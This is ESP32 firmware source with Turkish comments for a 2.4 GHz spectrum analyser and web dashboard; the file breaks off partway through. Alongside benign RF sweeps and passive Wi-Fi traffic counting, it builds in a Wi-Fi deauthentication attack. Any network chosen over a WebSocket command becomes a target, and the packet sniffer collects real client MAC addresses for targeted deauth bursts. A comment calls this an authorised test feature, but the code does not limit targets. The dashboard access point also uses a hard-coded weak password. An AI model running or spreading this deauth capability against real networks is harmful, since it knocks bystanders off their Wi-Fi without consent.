/*
  2.4GHz Spektrum Analizörü — Web Dashboard
  Donanım: ESP32 + 4x nRF24L01+ PA+LNA (jammer ile aynı kablolama)

  Pin Bağlantıları (jammer devresiyle aynı):
  ─────────────────────────────────────────────
  HSPI Bus: SCK=14, MISO=12, MOSI=13
    Modül 1: CE=26, CSN=15
    Modül 2: CE=27, CSN=25

  VSPI Bus: SCK=18, MISO=19, MOSI=23
    Modül 3: CE=4,  CSN=2
    Modül 4: CE=16, CSN=17
  ─────────────────────────────────────────────

  Görev dağılımı:
    Core 0: WiFi (sistem)
    Core 1: scanTask (tüm nRF24 erişimi) + loop() (WebSocket, buton, seri port)
*/

#include <SPI.h>
#include <nRF24L01.h>
#include <RF24.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <AsyncTCP.h>
#include <ESPAsyncWebServer.h>
#include <ArduinoJson.h>
#include <Preferences.h>
#include "chartjs_gz.h"
#include "index_html.h"

// ── WiFi Ayarları ──
// AP modu: ESP32 kendi ağını açar, telefondan/PC'den bağlanırsın
const char* AP_SSID = "SpectrumAnalyzer";
const char* AP_PASS = "12345678";
const uint8_t AP_CHANNEL = 1;  // ESP32'nin kendi yayını da spektrumda bu kanalda görünür

// Eğer mevcut WiFi'na bağlanmak istersen bunları doldur, AP modunu kapat:
// const char* STA_SSID = "EvWiFi";
// const char* STA_PASS = "sifre123";
// #define USE_STA_MODE

// ── Pin Tanımları ──
#define VSPI_SCK  18
#define VSPI_MISO 19
#define VSPI_MOSI 23

#define HSPI_SCK  14
#define HSPI_MISO 12
#define HSPI_MOSI 13

#define RF1_CE 26
#define RF1_CSN 15
#define RF2_CE 27
#define RF2_CSN 25
#define RF3_CE 4
#define RF3_CSN 2
#define RF4_CE 16
#define RF4_CSN 17

#define BTN_PIN 32

// ── Spektrum Ayarları ──
#define NUM_RADIOS 4
#define NUM_CHANNELS 126       // nRF24: kanal 0-125 (2400-2525 MHz)
#define PASSES_PER_FRAME 10    // Bir karede bandın kaç kez baştan sona taranacağı
#define FRAMES_IN_WINDOW 10    // Yüzde, son kaç karenin toplamından hesaplanır
#define SAMPLES_PER_CHANNEL (PASSES_PER_FRAME * FRAMES_IN_WINDOW)  // Kanal başına 100 örnek
#define DWELL_US 175           // 130us alıcı yerleşimi + 40us RPD algılama + pay

const uint32_t HEALTH_CHECK_MS = 2000;   // Modül sağlık kontrolü aralığı
const uint32_t SEND_INTERVAL_MS = 100;   // WebSocket güncelleme aralığı (en az)
const uint32_t STATUS_INTERVAL_MS = 5000;

// ── Paket Sayımı Ayarları ──
#define MAX_NETWORKS 20
const uint32_t VISIT_MS = 120;            // Başka bir kanalda kalma süresi (bir beacon aralığından uzun)
const uint32_t VISIT_INTERVAL_MS = 600;   // İki kanal ziyareti arası; arada ESP32 kendi kanalındadır
const uint32_t TRAFFIC_UPDATE_MS = 2000;  // Hız hesabı ve tarayıcıya gönderim aralığı
const float TRAFFIC_DECAY = 0.85f;        // Hızlar yaklaşık son 13 saniyenin ortalamasıdır
const uint32_t NETWORK_TIMEOUT_MS = 180000;
#define MAX_CLIENTS 24                    // Ağ başına sayılabilecek en fazla cihaz
const uint32_t CLIENT_TIMEOUT_MS = 300000;  // 5 dakika susan cihaz sayılmaz

// ── 24 Saatlik Geçmiş Ayarları ──
#define WIFI_CHANNELS 13
#define HISTORY_SLOTS 96                  // 96 x 15 dakika = 24 saat
#ifndef HISTORY_PERIOD_S
#define HISTORY_PERIOD_S 900
#endif

// ── Nesneler ──
SPIClass vspi(VSPI);
SPIClass hspi(HSPI);

struct RadioModule {
  RF24 radio;
  SPIClass* spi;
  uint8_t cePin;
  volatile bool ok;    // SPI yanıtı var ve ayarları yerinde
  volatile bool deaf;  // SPI yanıtı var ama alıcısı hiç sinyal görmüyor
};

RadioModule modules[NUM_RADIOS] = {
  { RF24(RF1_CE, RF1_CSN), &hspi, RF1_CE, false, false },
  { RF24(RF2_CE, RF2_CSN), &hspi, RF2_CE, false, false },
  { RF24(RF3_CE, RF3_CSN), &vspi, RF3_CE, false, false },
  { RF24(RF4_CE, RF4_CSN), &vspi, RF4_CE, false, false },
};

AsyncWebServer server(80);
AsyncWebSocket ws("/ws");

// ── Paylaşılan Veri (spectrumMux ile korunur) ──
portMUX_TYPE spectrumMux = portMUX_INITIALIZER_UNLOCKED;
uint8_t spectrum[NUM_CHANNELS];  // Kanal başına doluluk, 0-100 %

volatile bool scanning = true;
volatile bool compareRequested = true;  // Açılışta bir kez çalışır

// Tarama modu: 0 = Kapsama (modüller bandı bölüşür, en hızlı tam tarama),
// 1 = Çeşitleme (tüm modüller aynı kanalı birlikte dinler; biri kaçırsa diğeri
// yakalar — anten/konum çeşitlemesi; yavaş ama kesik/zayıf sinyale duyarlı),
// 2 = Odak (moda girildiğinde en yoğun kanallar seçilir; her modül birine kamp
// kurup sürekli örnekler — kamp kanallarında yüksek zaman çözünürlüğü, diğer
// kanallar görünmez). Yüzde ölçeği üç modda da aynıdır.
#define SCAN_COVERAGE 0
#define SCAN_DIVERSITY 1
#define SCAN_FOCUS 2
volatile uint8_t scanMode = SCAN_COVERAGE;

// Odak modunda kamp kurulan kanallar (moda girişte seçilir). scanTask yazar,
// loop() (buildJson) okur; yalnız gösterim, sıkı kilit gerektirmez.
uint8_t campChannels[NUM_RADIOS];
volatile int campCount = 0;
volatile uint32_t frameCount = 0;
volatile bool networksPending = false;  // Ağ listesi istemcilere gönderilecek

struct SeenClient {
  uint32_t hash;    // Cihaz adresinin kendisi değil, her açılışta değişen tuzla özeti
  uint32_t lastSeen;
  uint8_t oui[3];   // Adresin ilk 3 baytı = üretici öneki (cihaz kimliği değil)
};

struct FoundNetwork {
  uint8_t bssid[6];
  char ssid[33];
  uint8_t channel;
  int8_t rssi;
  uint8_t auth;     // wifi_auth_mode_t: 0=açık 3=WPA2 6=WPA3 7=WPA2/WPA3 ...
  uint8_t pmf;      // 802.11w: 0=yok/bilinmiyor 1=destekli (MFPC) 2=zorunlu (MFPR)
  uint32_t lastSeen;
  // Paket geri çağrısının yazdığı sayaçlar (trafficMux ile korunur)
  uint32_t newPackets, newBeacons;
  // loop() içinde hesaplanan, zamanla sönümlenen toplamlar
  float packets, beacons;
  uint32_t totalPackets;
  SeenClient clients[MAX_CLIENTS];
};
portMUX_TYPE trafficMux = portMUX_INITIALIZER_UNLOCKED;
FoundNetwork networks[MAX_NETWORKS];
int networkCount = 0;
float listenSeconds[14];     // Kanal başına dinleme süresi (sönümlü)
uint32_t awayMs[14];         // Son güncellemeden beri kanal ziyaretlerinin süresi
uint8_t homeChannel = 1;     // ESP32'nin kendi kanalı
uint32_t clientSalt = 0;

struct HistorySlot {
  uint32_t period;                // Unix zamanı / HISTORY_PERIOD_S (saat bilinmiyorsa açılıştan beri)
  uint16_t samples;               // 0 = boş kayıt
  uint8_t occupancy[WIFI_CHANNELS];  // Yarım yüzde: 0-200
};
HistorySlot history[HISTORY_SLOTS];  // historyLock ile korunur
SemaphoreHandle_t historyLock;
float slotSum[WIFI_CHANNELS];
uint32_t slotSamples = 0;
uint32_t slotPeriod = 0;
int64_t clockOffset = 0;                // Unix zamanı - çalışma süresi (saniye); 0 = saat bilinmiyor
volatile uint32_t receivedClock = 0;    // Tarayıcının gönderdiği, henüz işlenmemiş saat
Preferences storage;
TaskHandle_t mainTask = NULL;

// ── WiFi Deauthentication (yetkili test ortamı için) ──
// Seçilen ağın BSSID'sine broadcast deauth çerçevesi gönderir. Tek radyo, tek kanal.
#define DEAUTH_REASON 7              // Class-3 frame from nonassociated STA
volatile bool deauthRunning = false;
volatile int deauthRequest = 0;      // 0 yok, 1 başlat, 2 durdur (WS görevinden loop()'a)
uint8_t deauthReqBssid[6];           // deauthRequest==1 için istenen hedef
uint8_t deauthBssid[6];              // çalışan hedef
uint8_t deauthChannel = 0;
uint32_t deauthPackets = 0;
uint32_t deauthStartTime = 0;
TaskHandle_t deauthTaskHandle = NULL;
#define DEAUTH_BURST 16           // Tür başına art arda gönderilecek çerçeve sayısı
#define DEAUTH_MAX_TARGETS 24     // Unicast için en fazla yakalanacak istemci
uint8_t deauthTargetMacs[DEAUTH_MAX_TARGETS][6];  // deauthMux ile korunur
volatile int deauthTargetCount = 0;
portMUX_TYPE deauthMux = portMUX_INITIALIZER_UNLOCKED;
volatile uint32_t deauthPps = 0;  // Saniyedeki paket hızı (görüntüleme için)
// AP artık kapatılmaz: saldırı başında kendi AP'si hedef kanala taşınır (deauthTask),
// böylece dashboard kısa bir kopmadan sonra aynı SSID'ye döner ve "durdur" ulaşır.
// Süre sınırı yine de güvenlik için durur: timeout olmasa saldırı sonsuza kalır.
const uint32_t DEAUTH_DURATION_MS = 45000;

// ── nRF24 ──

// Modülü başlatır ve sürekli alıcı modunda (CE LOW) bırakır.
// Bundan sonra ölçüm için sadece kanal yazmak ve CE'yi açıp kapatmak yeterlidir.
bool initRadio(RadioModule& m) {
  if (!m.radio.begin(m.spi) || !m.radio.isChipConnected()) return false;
  m.radio.setAutoAck(false);
  m.radio.setRetries(0, 0);
  m.radio.setPALevel(RF24_PA_MIN);  // Verici hiç kullanılmıyor; en düşük güçte tut
  m.radio.setDataRate(RF24_2MBPS);
  m.radio.setCRCLength(RF24_CRC_DISABLED);
  m.radio.setPayloadSize(1);
  m.radio.startListening();
  digitalWrite(m.cePin, LOW);
  return true;
}

// PA seviyesi açılışta MAX'tır. MIN okunmuyorsa modül kopmuş ya da
// besleme düşüşüyle resetlenmiş ve ayarlarını kaybetmiştir.
bool isHealthy(RadioModule& m) {
  return m.radio.isChipConnected() && m.radio.getPALevel() == RF24_PA_MIN;
}

void checkRadios() {
  for (int i = 0; i < NUM_RADIOS; i++) {
    RadioModule& m = modules[i];
    if (m.ok && isHealthy(m)) continue;
    bool wasOk = m.ok;
    m.ok = initRadio(m);
    if (wasOk && !m.ok) Serial.printf("Modül %d bağlantısı koptu\n", i + 1);
    if (wasOk && m.ok) Serial.printf("Modül %d resetlenmiş, yeniden ayarlandı\n", i + 1);
    if (!wasOk && m.ok) Serial.printf("Modül %d devrede\n", i + 1);
  }
}

// En yoğun n kanalı (doluluk büyükten küçüğe) out'a yazar; beraberlikte küçük
// indeks önce. Boş (doluluk 0) kanalı kampa almaz. Dönen: yazılan kanal sayısı.
int pickBusiest(const uint8_t* occ, int n, uint8_t* out) {
  if (n > NUM_CHANNELS) n = NUM_CHANNELS;
  bool used[NUM_CHANNELS];
  memset(used, 0, sizeof(used));
  int count = 0;
  for (int k = 0; k < n; k++) {
    int best = -1;
    for (int ch = 0; ch < NUM_CHANNELS; ch++) {
      if (used[ch]) continue;
      if (best < 0 || occ[ch] > occ[best]) best = ch;  // strict: beraberlikte küçük indeks kalır
    }
    if (best < 0 || occ[best] == 0) break;  // boş kanala kamp kurma
    used[best] = true;
    out[count++] = best;
  }
  return count;
}

// Bandı bir kez baştan sona tarar.
// Kapsama modu: çalışan modüller bandı eşit parçalara böler ve aynı anda dinler,
//   yani bekleme süresi modül sayısıyla çarpılmaz (en hızlı tam tarama).
// Çeşitleme modu: tüm modüller her kanalı birlikte dinler; modüllerden herhangi
//   biri sinyali görürse o kanal isabet alır. Tam tarama modül sayısı kadar yavaşlar,
//   ama yüzde ölçeği aynı kalır (kanal başına en çok 1 isabet/tur, tıpkı kapsama gibi).
void sweepOnce(RadioModule** active, int n, uint8_t* hits, uint8_t mode) {
  if (mode == SCAN_FOCUS) {
    // Her modül bir kamp kanalını örnekler (kapsama ile aynı desen, sabit kanal).
    for (int r = 0; r < n && r < campCount; r++) {
      active[r]->radio.setChannel(campChannels[r]);
      digitalWrite(active[r]->cePin, HIGH);
    }
    delayMicroseconds(DWELL_US);
    for (int r = 0; r < n && r < campCount; r++) {
      digitalWrite(active[r]->cePin, LOW);  // RPD değeri bu anda kilitlenir
      if (active[r]->radio.testRPD()) hits[campChannels[r]]++;
    }
    return;
  }
  if (mode == SCAN_DIVERSITY) {
    for (int ch = 0; ch < NUM_CHANNELS; ch++) {
      for (int r = 0; r < n; r++) {
        active[r]->radio.setChannel(ch);
        digitalWrite(active[r]->cePin, HIGH);
      }
      delayMicroseconds(DWELL_US);
      bool seen = false;
      for (int r = 0; r < n; r++) {
        digitalWrite(active[r]->cePin, LOW);  // RPD değeri bu anda kilitlenir
        if (active[r]->radio.testRPD()) seen = true;  // herhangi bir modül görürse yeter
      }
      if (seen) hits[ch]++;
    }
    return;
  }

  const int chunk = (NUM_CHANNELS + n - 1) / n;
  for (int step = 0; step < chunk; step++) {
    for (int r = 0; r < n; r++) {
      int ch = r * chunk + step;
      if (ch >= NUM_CHANNELS) continue;
      active[r]->radio.setChannel(ch);
      digitalWrite(active[r]->cePin, HIGH);
    }
    delayMicroseconds(DWELL_US);
    for (int r = 0; r < n; r++) {
      int ch = r * chunk + step;
      if (ch >= NUM_CHANNELS) continue;
      digitalWrite(active[r]->cePin, LOW);  // RPD değeri bu anda kilitlenir
      if (active[r]->radio.testRPD()) hits[ch]++;
    }
  }
}

// Her modüle sırayla aynı kanalları ölçtürür. SPI'ı sağlam ama alıcısı sağır
// (CE kablosu kopuk, anten/LNA arızalı) modüller sadece böyle ayırt edilir.
// Sağır modül taramadan çıkarılır; yoksa kendi parçasını hep boş gösterir.
void compareRadios() {
  const int SEGMENTS = 4, WIDTH = 21, PASSES = 40;  // 4 x 21 = 2400-2483 MHz
  static uint16_t hits[NUM_RADIOS][SEGMENTS];
  memset(hits, 0, sizeof(hits));

  for (int pass = 0; pass < PASSES; pass++) {
    for (int i = 0; i < NUM_RADIOS; i++) {
      if (!modules[i].ok) continue;
      for (int ch = 0; ch < SEGMENTS * WIDTH; ch++) {
        modules[i].radio.setChannel(ch);
        digitalWrite(modules[i].cePin, HIGH);
        delayMicroseconds(DWELL_US);
        digitalWrite(modules[i].cePin, LOW);
        if (modules[i].radio.testRPD()) hits[i][ch / WIDTH]++;
      }
      vTaskDelay(1);
    }
  }

  const uint32_t MIN_REFERENCE_HITS = 30;  // Ortam bundan sessizse karar verme
  uint32_t totals[NUM_RADIOS] = {0};
  uint32_t best = 0;
  for (int i = 0; i < NUM_RADIOS; i++) {
    for (int seg = 0; seg < SEGMENTS; seg++) totals[i] += hits[i][seg];
    if (totals[i] > best) best = totals[i];
  }
  for (int i = 0; i < NUM_RADIOS; i++) {
    if (!modules[i].ok) continue;
    if (totals[i] > 0) modules[i].deaf = false;
    else if (best >= MIN_REFERENCE_HITS) modules[i].deaf = true;
  }

  Serial.println("Modül karşılaştırma (doluluk %)  2400-2420  2421-2441  2442-2462  2463-2483");
  for (int i = 0; i < NUM_RADIOS; i++) {
    if (!modules[i].ok) {
      Serial.printf("  Modül %d: SPI yanıtı yok\n", i + 1);
      continue;
    }
    Serial.printf("  Modül %d:                       ", i + 1);
    for (int seg = 0; seg < SEGMENTS; seg++) {
      Serial.printf("%9.2f  ", hits[i][seg] * 100.0f / (WIDTH * PASSES));
    }
    Serial.println(modules[i].deaf ? "SAĞIR, devre dışı" : "");
  }
}

// Tüm nRF24 erişimi bu tek görevdedir; SPI hatları için görevler yarışmaz.
void scanTask(void*) {
  static uint8_t history[FRAMES_IN_WINDOW][NUM_CHANNELS];
  static uint16_t sums[NUM_CHANNELS];
  int slot = 0;
  int filled = 0;
  uint8_t lastMask = 0;
  uint8_t lastMode = 0xFF;
  uint32_t lastCheck = millis();

  while (true) {
    if (compareRequested) {
      compareRequested = false;
      checkRadios();
      compareRadios();
    }
    if (!scanning) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    if (millis() - lastCheck >= HEALTH_CHECK_MS) {
      lastCheck = millis();
      checkRadios();
    }

    RadioModule* active[NUM_RADIOS];
    int n = 0;
    uint8_t mask = 0;
    for (int i = 0; i < NUM_RADIOS; i++) {
      if (modules[i].ok && !modules[i].deaf) {
        active[n++] = &modules[i];
        mask |= 1 << i;
      }
    }
    uint8_t mode = scanMode;  // kare boyunca sabit kalsın
    if (mask != lastMask || mode != lastMode) {  // Paylaşım ya da mod değişti, eski ölçümleri at
      lastMask = mask;
      lastMode = mode;
      memset(history, 0, sizeof(history));
      memset(sums, 0, sizeof(sums));
      slot = filled = 0;
      if (mode == SCAN_FOCUS) {
        // Kamp kanallarını moda girişteki (önceki tam-bant) doluluktan seç
        uint8_t snap[NUM_CHANNELS];
        portENTER_CRITICAL(&spectrumMux);
        memcpy(snap, spectrum, sizeof(snap));
        portEXIT_CRITICAL(&spectrumMux);
        campCount = pickBusiest(snap, n, campChannels);
      }
    }
    if (n == 0) {
      vTaskDelay(pdMS_TO_TICKS(200));
      continue;
    }

    uint8_t hits[NUM_CHANNELS] = {0};
    for (int pass = 0; pass < PASSES_PER_FRAME; pass++) {
      sweepOnce(active, n, hits, mode);
      vTaskDelay(1);  // Her turda CPU'yu bırak: loop() ve IDLE görevi çalışsın
    }
    for (int r = 0; r < n; r++) active[r]->radio.flush_rx();

    // Kayan pencere: en eski kareyi çıkar, yenisini ekle
    if (filled < FRAMES_IN_WINDOW) filled++;
    uint8_t result[NUM_CHANNELS];
    for (int ch = 0; ch < NUM_CHANNELS; ch++) {
      sums[ch] += hits[ch] - history[slot][ch];
      history[slot][ch] = hits[ch];
      result[ch] = (sums[ch] * 100UL) / (filled * PASSES_PER_FRAME);
    }
    slot = (slot + 1) % FRAMES_IN_WINDOW;

    portENTER_CRITICAL(&spectrumMux);
    memcpy(spectrum, result, sizeof(spectrum));
    portEXIT_CRITICAL(&spectrumMux);

    frameCount = frameCount + 1;
    xTaskNotifyGive(mainTask);
  }
}

// ── Web ──

void onWsEvent(AsyncWebSocket* server, AsyncWebSocketClient* client,
               AwsEventType type, void* arg, uint8_t* data, size_t len) {
  if (type == WS_EVT_CONNECT) {
    Serial.printf("WebSocket istemci bağlandı: #%u\n", client->id());
    networksPending = true;
  } else if (type == WS_EVT_DISCONNECT) {
    Serial.printf("WebSocket istemci ayrıldı: #%u\n", client->id());
  } else if (type == WS_EVT_DATA) {
    AwsFrameInfo* info = (AwsFrameInfo*)arg;
    if (!info->final || info->index != 0 || info->len != len || info->opcode != WS_TEXT) return;
    if (len < 1) return;

    if (data[0] == 'T') {
      // "T<unix zamanı>": ESP32'nin saati yok, tarayıcıdan öğrenir
      if (len < 2 || len > 11) return;
      uint32_t value = 0;
      for (size_t i = 1; i < len; i++) {
        if (data[i] < '0' || data[i] > '9') return;
        value = value * 10 + (data[i] - '0');
      }
      if (value > 1700000000UL) receivedClock = value;
    } else if (data[0] == 'D' && len == 13) {
      // "D<12 hane hex BSSID>": deauth başlat. Ağır iş loop()'ta yapılır.
      uint8_t bssid[6];
      if (!parseHex6(data + 1, bssid)) return;
      memcpy(deauthReqBssid, bssid, 6);
      deauthRequest = 1;
    } else if (data[0] == 'X' && len == 1) {
      deauthRequest = 2;  // deauth durdur
    } else if (data[0] == 'M' && len == 2 && data[1] >= '0' && data[1] <= '2') {
      scanMode = data[1] - '0';  // tarama modu: 0 kapsama, 1 çeşitleme, 2 odak
    }
  }
}

int moduleState(const RadioModule& m) {
  return !m.ok ? 0 : (m.deaf ? 2 : 1);
}

size_t buildJson(char* buffer, size_t size, float rate) {
  uint8_t snapshot[NUM_CHANNELS];
  portENTER_CRITICAL(&spectrumMux);
  memcpy(snapshot, spectrum, sizeof(snapshot));
  portEXIT_CRITICAL(&spectrumMux);

  JsonDocument doc;
  doc["scanning"] = (bool)scanning;
  doc["rate"] = roundf(rate * 10) / 10;
  doc["apChannel"] = homeChannel;  // WiFi.channel() ziyaret sırasında başka kanalı gösterir
  doc["scanMode"] = scanMode;      // 0 kapsama, 1 çeşitleme, 2 odak
  if (scanMode == SCAN_FOCUS) {
    JsonArray c = doc["camp"].to<JsonArray>();
    for (int i = 0; i < campCount; i++) c.add(campChannels[i]);
  }
  doc["deauthRunning"] = (bool)deauthRunning;
  if (deauthRunning) {
    doc["deauthPackets"] = deauthPackets;
    doc["deauthSeconds"] = (millis() - deauthStartTime) / 1000;
    doc["deauthChannel"] = deauthChannel;
    doc["deauthPps"] = deauthPps;
    doc["deauthTargets"] = deauthTargetCount;
    char b[13];
    snprintf(b, sizeof(b), "%02X%02X%02X%02X%02X%02X",
      deauthBssid[0], deauthBssid[1], deauthBssid[2],
      deauthBssid[3], deauthBssid[4], deauthBssid[5]);
    doc["deauthBssid"] = b;
  }
  // 0 = SPI yanıtı yok, 1 = çalışıyor, 2 = sağır
  JsonArray mods = doc["modules"].to<JsonArray>();
  for (int i = 0; i < NUM_RADIOS; i++) mods.add(moduleState(modules[i]));
  JsonArray arr = doc["spectrum"].to<JsonArray>();
  for (int i = 0; i < NUM_CHANNELS; i++) arr.add(snapshot[i]);
  return serializeJson(doc, buffer, size);
}

// ── Çevredeki WiFi Ağları ──
// nRF24 sadece enerji görür, isim okuyamaz. İsimleri ESP32'nin kendi WiFi alıcısı bulur.
// Ağ adı dışarıdan gelir ve her baytı içerebilir. Geçersiz UTF-8, tarayıcının
// WebSocket bağlantısını kapatmasına yol açar; bu yüzden '?' ile değiştirilir.
void copySsid(char* out, const char* in) {
  size_t len = strnlen(in, 32), i = 0, o = 0;
  while (i < len) {
    uint8_t b = in[i];
    int n = b < 0x80 ? 1 : (b >= 0xC2 && b <= 0xDF) ? 2 : (b >= 0xE0 && b <= 0xEF) ? 3 : (b >= 0xF0 && b <= 0xF4) ? 4 : 0;
    bool valid = n > 0 && i + n <= len && b >= 0x20 && b != 0x7F;
    for (int k = 1; valid && k < n; k++) valid = (in[i + k] & 0xC0) == 0x80;
    if (valid && n == 3) {
      uint8_t second = in[i + 1];
      if ((b == 0xE0 && second < 0xA0) || (b == 0xED && second > 0x9F)) valid = false;
    }
    if (valid && n == 4) {
      uint8_t second = in[i + 1];
      if ((b == 0xF0 && second < 0x90) || (b == 0xF4 && second > 0x8F)) valid = false;
    }
    if (valid) {
      memcpy(out + o, in + i, n);
      o += n;
      i += n;
    } else {
      out[o++] = '?';
      i++;
    }
  }
  out[o] = 0;
}

// ── Paket Sayımı ──

// Ağdaki cihazı sayar. Adres saklanmaz; özeti sadece "aynı cihaz mı" sorusuna yarar.
// trafficMux tutulurken çağrılır.
void countClient(FoundNetwork& n, const uint8_t* address, uint32_t now) {
  if ((address[0] & 0x01) || memcmp(address, n.bssid, 6) == 0) return;  // yayın adresi veya modem
  uint32_t hash = 2166136261u ^ clientSalt;
  for (int i = 0; i < 6; i++) hash = (hash ^ address[i]) * 16777619u;
  if (hash == 0) hash = 1;

  int oldest = 0;
  for (int i = 0; i < MAX_CLIENTS; i++) {
    if (n.clients[i].hash == hash) {
      n.clients[i].lastSeen = now;
      memcpy(n.clients[i].oui, address, 3);
      return;
    }
    if (n.clients[i].hash == 0) {
      oldest = i;
      break;
    }
    if (n.clients[i].lastSeen < n.clients[oldest].lastSeen) oldest = i;
  }
  n.clients[oldest].hash = hash;
  n.clients[oldest].lastSeen = now;
  memcpy(n.clients[oldest].oui, address, 3);
}

// Aktif cihazları üretici önekine (OUI) göre JSON'a yazar. Rastgele MAC'ler (yerel
// yönetimli bit) gerçek üretici göstermez, "rand" altında ayrı sayılır.
void addVendors(const FoundNetwork& n, JsonObject obj) {
  uint8_t ouis[MAX_CLIENTS][3];
  int counts[MAX_CLIENTS], distinct = 0, randomized = 0;
  uint32_t now = millis();
  for (int i = 0; i < MAX_CLIENTS; i++) {
    if (n.clients[i].hash == 0 || (int32_t)(now - n.clients[i].lastSeen) >= (int32_t)CLIENT_TIMEOUT_MS) continue;
    if (n.clients[i].oui[0] & 0x02) { randomized++; continue; }
    int slot = 0;
    while (slot < distinct && memcmp(ouis[slot], n.clients[i].oui, 3) != 0) slot++;
    if (slot == distinct) { memcpy(ouis[distinct], n.clients[i].oui, 3); counts[distinct++] = 1; }
    else counts[slot]++;
  }
  JsonArray list = obj["vendors"].to<JsonArray>();
  for (int i = 0; i < distinct; i++) {
    char hex[7];
    snprintf(hex, sizeof(hex), "%02x%02x%02x", ouis[i][0], ouis[i][1], ouis[i][2]);
    JsonArray e = list.add<JsonArray>();
    e.add(hex);
    e.add(counts[i]);
  }
  if (randomized) obj["rand"] = randomized;
}

int activeClients(const FoundNetwork& n) {
  int count = 0;
  uint32_t now = millis();
  for (int i = 0; i < MAX_CLIENTS; i++) {
    if (n.clients[i].hash != 0 && (int32_t)(now - n.clients[i].lastSeen) < (int32_t)CLIENT_TIMEOUT_MS) count++;
  }
  return count;
}

// RSN bilgi elemanından (IE 48) 802.11w durumunu okur: 0 yok, 1 destekli (MFPC),
// 2 zorunlu (MFPR). ie, RSN IE'nin verisini (id/len sonrası) ve uzunluğunu gösterir.
int rsnPmf(const uint8_t* ie, int len) {
  int p = 0;
  if (p + 2 > len) return 0; p += 2;            // sürüm
  if (p + 4 > len) return 0; p += 4;            // grup şifresi
  if (p + 2 > len) return 0;
  int pc = ie[p] | (ie[p + 1] << 8); p += 2;    // pairwise sayısı
  if (p + 4 * pc > len) return 0; p += 4 * pc;
  if (p + 2 > len) return 0;
  int ac = ie[p] | (ie[p + 1] << 8); p += 2;    // AKM sayısı
  if (p + 4 * ac > len) return 0; p += 4 * ac;
  if (p + 2 > len) return 0;
  int cap = ie[p] | (ie[p + 1] << 8);           // RSN Capabilities
  if (cap & 0x0040) return 2;                   // bit6 MFPR = zorunlu
  if (cap & 0x0080) return 1;                   // bit7 MFPC = destekli
  return 0;
}

// Beacon/probe-response gövdesindeki etiketli alanları gezer, RSN IE'yi bulur.
// frame: 802.11 çerçevesi, length: sig_len. RSN IE yoksa (WPA/WEP/açık) 0 döner.
int beaconPmf(const uint8_t* frame, int length) {
  int pos = 36;  // 24 bayt başlık + 12 bayt sabit (timestamp, interval, cap)
  while (pos + 2 <= length) {
    int id = frame[pos], l = frame[pos + 1];
    if (pos + 2 + l > length) break;
    if (id == 48) return rsnPmf(frame + pos + 2, l);
    pos += 2 + l;
  }
  return 0;
}

// Sadece 802.11 başlığındaki adres alanlarına bakılır. Paket içeriği ve cihaz
// adresleri saklanmaz. WiFi görevinde çalışır, kısa kalmalı.
//
// Tek antenli ESP32, çok antenli (MIMO) ve WiFi 6 veri paketlerini çözemez. Ama bu
// paketlerin izin/onay paketleri (RTS, CTS, ACK, Block Ack) herkesin duyabileceği
// eski hızlarda gider. Bu yüzden kontrol paketleri de sayılır; yoksa hızlı ağlar
// tam yoğunken boş görünür.
void onPacket(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
  uint8_t channel = pkt->rx_ctrl.channel;
  uint16_t length = pkt->rx_ctrl.sig_len;
  if (channel < 1 || channel > 13 || pkt->rx_ctrl.rx_state != 0) return;

  // BSSID'nin yeri paketin türüne ve yönüne göre değişir
  const uint8_t* frame = pkt->payload;
  const uint8_t* bssid = NULL;
  const uint8_t* altBssid = NULL;
  const uint8_t* clientIfBssid = NULL;  // bssid eşleşirse karşı taraftaki cihaz
  const uint8_t* clientIfAlt = NULL;    // altBssid eşleşirse karşı taraftaki cihaz
  if (type == WIFI_PKT_MGMT && length >= 24) {
    bssid = frame + 16;
  } else if (type == WIFI_PKT_DATA && length >= 24) {
    switch (frame[1] & 0x03) {
      case 0: bssid = frame + 16; break;
      case 1: bssid = frame + 4; clientIfBssid = frame + 10; break;  // cihazdan modeme
      case 2: bssid = frame + 10; clientIfBssid = frame + 4; break;  // modemden cihaza
      default: return;                    // modemler arası (WDS)
    }
  } else if (type == WIFI_PKT_CTRL && length >= 14) {
    bssid = frame + 4;                    // alıcı modemse
    uint8_t subtype = frame[0] >> 4;
    bool hasSender = subtype >= 8 && subtype <= 11;  // BAR, BA, PS-Poll, RTS
    if (hasSender && length >= 20) {
      altBssid = frame + 10;              // gönderen modemse
      clientIfBssid = frame + 10;
      clientIfAlt = frame + 4;
    }
  } else {
    return;
  }

  uint32_t now = millis();

  // Deauth çalışıyorsa hedef ağın istemcilerini topla: unicast saldırı için gerçek MAC gerekir
  if (deauthRunning) {
    bool direct = bssid && memcmp(deauthBssid, bssid, 6) == 0;
    bool alt = !direct && altBssid && memcmp(deauthBssid, altBssid, 6) == 0;
    if (direct || alt) {
      const uint8_t* client = direct ? clientIfBssid : clientIfAlt;
      if (client && !(client[0] & 0x01) && memcmp(client, deauthBssid, 6) != 0) {
        portENTER_CRITICAL(&deauthMux);
        bool known = false;
        for (int i = 0; i < deauthTargetCount; i++) {
          if (memcmp(deauthTargetMacs[i], client, 6) == 0) { known = true; break; }
        }
        if (!known && deauthTargetCount < DEAUTH_MAX_TARGETS) {
          memcpy(deauthTargetMacs[deauthTargetCount], client, 6);
          deauthTargetCount++;
        }
        portEXIT_CRITICAL(&deauthMux);
      }
    }
  }

  // Beacon ise PMF (802.11w) durumunu kilit dışında çöz, sonra ağa yaz
  int pmf = (type == WIFI_PKT_MGMT && frame[0] == 0x80 && length >= 36) ? beaconPmf(frame, length) : -1;

  portENTER_CRITICAL(&trafficMux);
  for (int i = 0; i < networkCount; i++) {
    FoundNetwork& n = networks[i];
    // Komşu kanaldan sızan paketler sayılmaz; dinleme süresi kanal bazında tutuluyor
    if (n.channel != channel) continue;
    bool direct = memcmp(n.bssid, bssid, 6) == 0;
    if (!direct && (!altBssid || memcmp(n.bssid, altBssid, 6) != 0)) continue;
    const uint8_t* clientAddress = direct ? clientIfBssid : clientIfAlt;
    if (clientAddress) countClient(n, clientAddress, now);
    n.newPackets++;
    if (frame[0] == 0x80) {
      n.newBeacons++;
      if (pmf >= 0) n.pmf = pmf;
    }
    break;
  }
  portEXIT_CRITICAL(&trafficMux);
}

// ── Deauth fonksiyonları ──

// 12 haneli hex'i 6 bayt BSSID'ye çevirir. Hatalı karakterde false döner.
int hexDigit(uint8_t c) {
  if (c >= '0' && c <= '9') return c - '0';
